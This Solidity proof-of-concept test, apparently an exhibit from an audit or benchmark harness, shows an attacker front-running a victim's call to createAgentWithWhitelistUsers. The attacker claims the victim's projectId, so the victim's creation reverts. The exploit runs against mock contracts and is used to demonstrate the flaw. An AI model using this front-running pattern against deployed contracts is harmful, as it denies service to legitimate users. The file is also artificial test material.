// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_295_L02_r3 is ExhibitHarness {
    MockERC721 nft;
    address attacker = address(0xA77AC);
    address victim1 = address(0xB0B1);
    address victim2 = address(0xB0B2);

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim1, 1);
        nft.mint(victim2, 2);
        nft.mint(attacker, 3);
        blueprint.addWhitelistAddress(victim1);
        blueprint.addWhitelistAddress(victim2);
        blueprint.addWhitelistAddress(attacker);
    }

    function _createData(bytes32 pid, uint256 tokenId) private pure returns (bytes memory) {
        return abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithWhitelistUsers(bytes32,string,address,string,uint256)")),
            pid,
            "proposal",
            address(0),
            "https://example.com",
            tokenId
        );
    }

    function exploit() internal override {
        _setup();
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        bytes32 P1 = keccak256("project1");
        bytes32 P2 = keccak256("project2");

        _attacker(attacker);

        // Probe before: victim1 legitimately creates agent with fresh projectId P1
        vm.prank(victim1);
        bool okBefore = _probe("whitelistCreate", address(blueprint), _createData(P1, 1));
        assertTrue(okBefore, "legit create failed before attack");

        // Attacker front-runs victim2's pending creation for P2, claiming the projectId
        vm.prank(attacker);
        bytes32 attackerReq = blueprint.createAgentWithWhitelistUsers(
            P2, "proposal", address(0), "https://example.com", 3
        );
        assertTrue(attackerReq != bytes32(0), "attacker front-run did not succeed");

        // Probe after: victim2's fresh creation with P2 must now revert due to collision
        vm.prank(victim2);
        bool okAfter = _probe("whitelistCreate", address(blueprint), _createData(P2, 2));
        assertFalse(okAfter, "victim2 create should be blocked by projectId collision");

        _impact("dos_blocked", 1);
    }
}
